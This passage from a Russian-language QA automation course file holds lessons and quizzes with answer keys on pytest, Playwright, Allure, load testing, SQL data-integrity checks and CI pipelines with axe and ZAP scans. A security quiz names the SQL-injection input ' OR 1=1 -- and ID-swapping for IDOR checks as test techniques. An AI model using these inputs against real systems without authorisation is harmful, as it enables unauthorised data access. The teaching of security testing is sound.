                  code: 'import json, pathlib, pytest\nfrom playwright.sync_api import Page\n\nAXE = pathlib.Path(\'node_modules/axe-core/axe.min.js\').read_text(encoding=\'utf-8\')\nTAGS = [\'wcag2a\', \'wcag2aa\', \'wcag21a\', \'wcag21aa\', \'wcag22aa\']\n\ndef test_checkout_a11y(page: Page):\n    page.goto(\'/checkout\')\n    page.add_script_tag(content=AXE)\n    result = page.evaluate(\'(tags) => axe.run(document, {runOnly: {type: "tag", values: tags}})\', TAGS)\n    bad = [v for v in result[\'violations\'] if v[\'impact\'] in (\'critical\', \'serious\')]\n    assert not bad, json.dumps([\n        {\'id\': v[\'id\'], \'impact\': v[\'impact\'], \'nodes\': [n[\'target\'] for n in v[\'nodes\']]}\n        for v in bad], ensure_ascii=False, indent=2)',
                },
                {
                  type: 'code',
                  caption: 'Quality gate в GitHub Actions',
                  lang: 'yaml',
                  code: 'name: a11y\non: [pull_request]\njobs:\n  axe:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-python@v5\n        with: {python-version: \'3.12\'}\n      - run: pip install -r requirements.txt && playwright install --with-deps chromium\n      - run: npm ci && pytest tests/a11y --alluredir=allure-results\n      - uses: actions/upload-artifact@v4\n        if: always()\n        with: {name: allure-results, path: allure-results}',
                },
                {
                  type: 'note',
                  text: 'Автоматический a11y-гейт не отменяет ручной аудит: он ловит регресс, а не проектные ошибки. Держите пару ключевых страниц в nightly-прогоне с полным набором правил, обновляйте axe-core вместе с зависимостями и пересматривайте allowlist известных нарушений: он должен уменьшаться, а не расти.',
                },
              ],
            },
          ],
        },
      ],
    },
    {
      id: 'qa-a-m9',
      title: 'Практикум',
      lessons: [
        {
          id: 'qa-l80',
          title: 'Практика: pytest, Allure, Playwright, SQL, нагрузка и безопасность',
          minutes: 35,
          steps: [
            {
              id: 'qa-l80-s1',
              title: 'Scope фикстуры',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Какой scope выбрать для фикстуры, которая один раз подключается к тестовой БД на весь прогон?',
                options: [
                  { id: 'a', text: 'function' },
                  { id: 'b', text: 'class' },
                  { id: 'c', text: 'module' },
                  { id: 'd', text: 'session' },
                ],
                correct: ['d'],
                explanation: 'session создаёт подключение один раз на всю сессию pytest и закрывает в конце. function — на каждый тест (медленно, но изолированно). Для БД обычно session или module.',
              },
            },
            {
              id: 'qa-l80-s2',
              title: 'Жизненный цикл фикстуры с yield и Allure-отчёта',
              type: 'quiz',
              quiz: {
                kind: 'sorting',
                question: 'Расставьте этапы выполнения автотеста с фикстурой `yield` и генерацией Allure-отчёта в правильном порядке',
                items: [
                  'Выполнение setup-части фикстуры (код до ключевого слова yield)',
                  'Выполнение тела теста и шагов @allure.step',
                  'Выполнение teardown-части фикстуры (очистка данных после yield)',
                  'Сохранение результатов в директорию --alluredir=allure-results',
                  'Сборка интерактивного HTML-отчёта через allure generate / serve',
                ],
                correct: [
                  'Выполнение setup-части фикстуры (код до ключевого слова yield)',
                  'Выполнение тела теста и шагов @allure.step',
                  'Выполнение teardown-части фикстуры (очистка данных после yield)',
                  'Сохранение результатов в директорию --alluredir=allure-results',
                  'Сборка интерактивного HTML-отчёта через allure generate / serve',
                ],
                explanation: 'Сначала отрабатывает setup до yield, затем сам тест, затем гарантированный teardown после yield, после чего формируется отчёт.',
              },
            },
            {
              id: 'qa-l80-s3',
              title: 'Лучший локатор Playwright',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Какой локатор в Playwright самый устойчивый к изменениям вёрстки?',
                options: [
                  { id: 'a', text: 'page.locator("div > button.submit")' },
                  { id: 'b', text: 'page.get_by_role("button", name="Отправить")' },
                  { id: 'c', text: 'page.locator("xpath=//button")' },
                  { id: 'd', text: 'page.locator(".btn-primary")' },
                ],
                correct: ['b'],
                explanation: 'get_by_role ищет по ARIA-роли и доступному имени. Он не ломается при смене CSS-классов или структуры DOM.',
              },
            },
            {
              id: 'qa-l80-s4',
              title: 'Перехват сети в Playwright (page.route)',
              type: 'quiz',
              quiz: {
                kind: 'cloze',
                question: 'Допишите код Playwright для перехвата запроса к `/api/orders` и возврата мокового ответа со статусом `500`:',
                text: 'page.____("**/api/orders", lambda route: route.____(status=500))',
                blanks: [
                  { accepted: ['route'], hint: 'метод перехвата маршрута' },
                  { accepted: ['fulfill'], hint: 'метод возврата подменённого ответа' },
                ],
                explanation: 'page.route() перехватывает сетевой запрос по шаблону URL, а route.fulfill() возвращает искусственный HTTP-ответ без обращения к реальному серверу.',
              },
            },
            {
              id: 'qa-l80-s5',
              title: 'Playwright expect',
              type: 'quiz',
              quiz: {
                kind: 'code',
                question: 'Напишите проверку, что элемент с текстом «Добро пожаловать» виден. Используйте get_by_text и expect.',
                starterCode: 'expect(',
                mustInclude: [
                  { pattern: 'get_by_text', message: 'Нужен локатор get_by_text' },
                  { pattern: 'to_be_visible', message: 'Нужна проверка to_be_visible' },
                  { pattern: 'Добро пожаловать', message: 'Нужен текст «Добро пожаловать»' },
                ],
                explanation: 'expect(page.get_by_text("Добро пожаловать")).to_be_visible()',
              },
            },
            {
              id: 'qa-l80-s6',
              title: 'Инструменты и практики QA Automation',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте инструмент и задачу, которую он решает в автоматизации',
                pairs: [
                  { left: 'pytest-xdist (-n auto)', right: 'Параллельный запуск тестов в нескольких изолированных процессах' },
                  { left: 'Playwright Trace Viewer', right: 'Пошаговая перемотка упавшего UI-теста с DOM-снимками, сетью и консолью' },
                  { left: 'Pact / Schemathesis', right: 'Контрактное тестирование совместимости API между клиентом и сервером' },
                  { left: 'axe-core + Playwright', right: 'Автоматический аудит доступности (WCAG / a11y) в CI/CD' },
                ],
                explanation: 'xdist параллелит прогон, Trace Viewer помогает разбирать падения UI, Pact/Schemathesis контролируют контракты API, а axe-core проверяет accessibility.',
              },
            },
            {
              id: 'qa-l80-s7',
              title: 'Виды нагрузочного тестирования',
              type: 'quiz',
              quiz: {
                kind: 'table',
                question: 'Отметьте, какой вид нагрузочного тестирования соответствует каждому сценарию',
                columns: ['Spike', 'Soak (Endurance)', 'Stress'],
                rows: [
                  { label: 'Мгновенный взрывной скачок пользователей в 10 раз за 10 секунд (эффект «Чёрной пятницы»)', correct: ['Spike'] },
                  { label: 'Длительный прогон под штатной нагрузкой в течение 12–24 часов для поиска утечек памяти', correct: ['Soak (Endurance)'] },
                  { label: 'Плавное повышение нагрузки выше пределов системы до точки отказа и проверка восстановления', correct: ['Stress'] },
                ],
                explanation: 'Spike проверяет реакцию на резкий скачок, Soak ищет накопительные утечки памяти и соединений за долгие часы, а Stress находит предел прочности.',
              },
            },
            {
              id: 'qa-l80-s8',
              title: 'Little\'s Law',
              type: 'quiz',
              quiz: {
                kind: 'number',
                question: 'Система обрабатывает 300 RPS, средняя latency 0.2 сек. Сколько одновременных запросов «в полёте»? (L = λ × W)',
                correct: 60,
                explanation: 'L = 300 × 0.2 = 60. То есть одновременно в обработке находится 60 запросов. По этому числу планируют ресурсы серверов и connection pool.',
              },
            },
            {
              id: 'qa-l80-s9',
              title: 'OWASP Top 10 и уязвимости',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Какие из перечисленных проверок относятся к тестированию безопасности веб-приложений?',
                options: [
                  { id: 'a', text: 'Подмена идентификатора в запросе GET /api/orders/124 для проверки IDOR (Broken Access Control)' },
                  { id: 'b', text: 'Проверка флагов HttpOnly и SameSite у сессионных cookies' },
                  { id: 'c', text: 'Ввод специальных символов и SQL-конструкций (\' OR 1=1 --) в поля поиска и логина' },
                  { id: 'd', text: 'Измерение FPS при прокрутке главной страницы' },
                ],
                correct: ['a', 'b', 'c'],
                explanation: 'Проверка IDOR, защита сессионных кук (от XSS и CSRF) и тестирование на инъекции — базовый чек-лист безопасности.',
              },
            },
            {
              id: 'qa-l80-s10',
              title: 'IDOR',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Как проверить IDOR (Insecure Direct Object Reference)?',
                options: [
                  { id: 'a', text: 'Нажать в UI на другой заказ и посмотреть' },
                  { id: 'b', text: 'Изменить id в запросе API на чужой и посмотреть ответ (200 = дыра, 403/404 = защита)' },
                  { id: 'c', text: 'Открыть сайт в другом браузере' },
                  { id: 'd', text: 'Перезагрузить страницу' },
                ],
                correct: ['b'],
                explanation: 'IDOR проверяется на уровне API, а не UI: UI может скрывать чужие объекты, но API может их отдавать. Меняем /users/123 на /users/124 с тем же токеном.',
              },
            },
            {
              id: 'qa-l80-s11',
              title: 'Песочница SQL: сверка целостности данных после E2E-теста',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'После прохождения автотеста оформления заказа нужно убедиться в БД, что в таблице `users` не появилось дубликатов `email`. Напишите SQL-запрос, который выведет `email` и количество повторений (`cnt`), встречающиеся больше 1 раза.',
                },
                {
                  type: 'sandbox',
                  sandbox: {
                    schema:
                      'CREATE TABLE users (id INTEGER, email TEXT);\nINSERT INTO users VALUES\n  (1, \'anna@test.com\'),\n  (2, \'boris@test.com\'),\n  (3, \'anna@test.com\'),\n  (4, \'vera@test.com\'),\n  (5, \'anna@test.com\');',
                    task: 'Найдите дублирующиеся `email` в таблице `users` и выведите `email` и количество повторений (колонка `cnt`) для записей, где `COUNT(*) > 1`.',
                    solution:
                      'SELECT email, COUNT(*) AS cnt\nFROM users\nGROUP BY email\nHAVING COUNT(*) > 1;',
                    expected: {
                      columns: ['email', 'cnt'],
                      rows: [['anna@test.com', 3]],
                      order: 'order',
                    },
                    hint: 'Используйте GROUP BY email и HAVING COUNT(*) > 1.',
                  },
                },
                {
                  type: 'p',
                  text: 'Разбор задания. Проверка «заказ появился на экране» ничего не говорит о целостности данных: UI мог показать кэш, запрос мог пройти дважды, а транзакция — откатиться частично. Поэтому после E2E-сценария имеет смысл сверять инварианты в БД отдельным слоем. Для интернет-магазина это: уникальность email и номера заказа, сумма заказа равна сумме позиций минус скидка, остаток товара уменьшился ровно на количество, повторная отправка формы не создаёт второй заказ (идемпотентность), у оплаченного заказа есть платёж, нет осиротевших строк. SQL-запрос из задания — простейший пример такого инварианта.',
                },
                {
                  type: 'table',
                  caption: 'Инварианты, которые стоит проверять после E2E',
                  head: ['Инвариант', 'Как проверить', 'Что означает провал'],
                  rows: [
                    ['Уникальность email', 'GROUP BY email HAVING COUNT(*) > 1', 'дубли при регистрации или ретрае'],
                    ['Сумма заказа', 'orders.total = SUM(items.price * qty) - discount', 'ошибка расчёта или гонка'],
                    ['Остаток товара', 'stock_after = stock_before - qty', 'двойное списание или пропуск'],
                    ['Идемпотентность', 'один заказ на один Idempotency-Key', 'повторное создание при retry'],
                    ['Связность', 'нет заказов без пользователя, платежей без заказа', 'осиротевшие строки'],
                    ['Статус', 'paid ⇒ есть payment с тем же order_id', 'рассинхрон статусов'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'SQL-проверка как pytest-шаг с read-only подключением',
                  lang: 'python',
                  code: 'import os, pytest, allure\nimport psycopg2\n\n@pytest.fixture(scope=\'session\')\ndef db():\n    conn = psycopg2.connect(os.environ[\'DB_DSN\'])   # пользователь только с SELECT\n    yield conn\n    conn.close()\n\ndef test_no_duplicate_emails(db):\n    with db.cursor() as cur:\n        cur.execute(\'SELECT email, COUNT(*) AS cnt FROM users GROUP BY email HAVING COUNT(*) > 1\')\n        duplicates = cur.fetchall()\n    allure.attach(str(duplicates), \'duplicates\', allure.attachment_type.TEXT)\n    assert duplicates == [], f\'дубли email: {duplicates}\'\n\ndef test_order_total_matches_items(db, order_id):\n    with db.cursor() as cur:\n        cur.execute(\'\'\'\n            SELECT o.id, o.total, COALESCE(SUM(i.price * i.qty), 0) AS items_total\n            FROM orders o LEFT JOIN order_items i ON i.order_id = o.id\n            WHERE o.id = %s GROUP BY o.id, o.total\n        \'\'\', (order_id,))\n        row = cur.fetchone()\n    assert row is not None and row[1] == row[2], f\'сумма не сходится: {row}\'',
                },
                {
                  type: 'note',
                  text: 'Подключайтесь к БД тестовым пользователем только с SELECT и не чистите данные напрямую — очистка через API или фикстуру приложения, иначе тест перестанет проверять реальный путь. Если в базе есть персональные данные, не тащите их в отчёт: прикрепляйте только агрегаты и идентификаторы. И помните: SQL-проверка — дополнение к API-проверке, а не её замена, потому что API может врать так же, как UI.',
                },
              ],
            },
            {
              id: 'qa-l80-s12',
              title: 'Тренажёр: параллельный запуск тестов с Allure и разбор Trace Playwright',
              type: 'theory',
              blocks: [
                {
                  type: 'terminal',
                  terminal: {
                    prompt: 'qa@autotests:~/project$',
                    task: 'Запустите смоук-тесты (-m smoke) параллельно на всех ядрах (-n auto) с сохранением результатов в --alluredir=allure-results, откройте отчёт командой allure serve allure-results и запустите просмотрщик трассировки Playwright для файла trace.zip.',
                    commands: [
                      {
                        instruction: 'Шаг 1: Запустите pytest с маркером -m smoke, параллельно -n auto и сбором отчёта в --alluredir=allure-results',
                        acceptedPatterns: [
                          '^pytest\\s+(?=.*-m\\s+["\']?smoke["\']?)(?=.*-n\\s+auto)(?=.*--alluredir(=|\\s+)allure-results).*$',
                        ],
                        output: '4 workers [12 items]\n............ [100%]\n12 passed in 3.40s',
                      },
                      {
                        instruction: 'Шаг 2: Сгенерируйте и откройте HTML-отчёт командой allure serve allure-results',
                        acceptedPatterns: ['^allure\\s+serve\\s+allure-results/?$'],
                        output: 'Generating report to temp directory...\nReport successfully generated.\nStarting web server on http://127.0.0.1:52410',
                      },
                      {
                        instruction: 'Шаг 3: Откройте трассировку Playwright для файла trace.zip (playwright show-trace trace.zip)',
                        acceptedPatterns: ['^playwright\\s+show-trace\\s+trace\\.zip$'],
                        output: 'Opening Playwright Trace Viewer for trace.zip...',
                      },
                    ],
                    solution: 'pytest -m smoke -n auto --alluredir=allure-results\nallure serve allure-results\nplaywright show-trace trace.zip',
                    hint: 'Используйте pytest -m smoke -n auto --alluredir=allure-results, затем allure serve allure-results и playwright show-trace trace.zip.',
                  },
                },
                {
                  type: 'p',
                  text: 'Финальный пайплайн собирает разные виды проверок в один поток с разной скоростью и разными воротами. Идея простая: быстрые проверки идут первыми и блокируют merge, медленные — ночью и перед релизом. Типовой порядок: линтеры и юнит-тесты → API-контракты → E2E UI на Playwright с pytest-xdist → SQL-инварианты после сценариев → a11y (axe) → security baseline (ZAP) → нагрузочный смоук (k6/Locust). Каждый этап оставляет артефакт: Allure-результаты, trace.zip, HTML-отчёт ZAP, графики нагрузки. Падение critical/serious или превышение p95-порога останавливает конвейер, остальное уходит в отчёт. Параллельность ломает тесты, которые делят данные: каждому воркеру xdist нужен свой набор пользователей и заказов (fixture по worker_id), иначе SQL-инварианты начнут падать на чужих данных. В нагрузочном смоуке проверяйте не «выдержал ли сервер», а деградацию: p95 latency, error rate и отсутствие ошибок целостности после прогона. Версии axe, k6, ZAP и Playwright закрепляйте, иначе «вчера было зелёное» превращается в расследование.',
                },
                {
                  type: 'mermaid',
                  caption: 'Один пайплайн, разные ворота',
                  code: 'flowchart LR\n  L[lint + unit] --> A[API-контракты]\n  A --> E[E2E Playwright + xdist]\n  E --> S[SQL-инварианты]\n  S --> Y[a11y axe]\n  Y --> Z[ZAP baseline]\n  Z --> K[нагрузочный смоук]\n  E -. trace при падении .-> T[(trace.zip)]\n  E --> R[(allure-results)]\n  Y --> R\n  Z --> R',
                },
                {
                  type: 'table',
                  caption: 'Этапы, инструменты и ворота',
                  head: ['Этап', 'Инструмент', 'Ворота', 'Артефакт'],
                  rows: [
                    ['Статический анализ', 'ruff, mypy, eslint', 'ошибки блокируют PR', 'лог'],
                    ['API-контракты', 'pytest + schemathesis', 'расхождение схемы', 'отчёт'],
                    ['E2E UI', 'Playwright + pytest-xdist', 'падение теста', 'allure + trace'],
                    ['SQL-инварианты', 'psycopg2 + pytest', 'нарушение целостности', 'таблица'],
                    ['a11y', 'axe-core + pa11y', 'critical/serious', 'violations.json'],
                    ['Безопасность', 'ZAP baseline', 'новые high/medium', 'zap.html'],
                    ['Нагрузка', 'k6 / Locust', 'p95, error rate', 'графики'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Скелет CI: быстрые ворота на PR, полный прогон ночью',
                  lang: 'yaml',
                  code: 'name: qa-pipeline\non:\n  pull_request:\n  schedule:\n    - cron: \'0 2 * * *\'\njobs:\n  fast:\n    if: github.event_name == \'pull_request\'\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: pip install -r requirements.txt\n      - run: ruff check . && pytest -m smoke -n auto --alluredir=allure-results\n      - run: pytest tests/a11y --alluredir=allure-results\n  nightly:\n    if: github.event_name == \'schedule\'\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: pip install -r requirements.txt && playwright install --with-deps chromium\n      - run: pytest -m \'not slow\' -n auto --dist loadscope --tracing=retain-on-failure --alluredir=allure-results\n      - run: allure generate allure-results --clean -o allure-report\n      - run: k6 run --quiet tests/load/smoke.js\n      - run: docker run --rm -t ghcr.io/zaproxy/zaproxy:stable zap-baseline.py -t "$STAGING_URL" -J zap.json -I\n      - uses: actions/upload-artifact@v4\n        if: always()\n        with: {name: qa-artifacts, path: \'allure-report/**\'}',
                },
              ],
            },
          ],
        },
      ],
    },
  ],
};
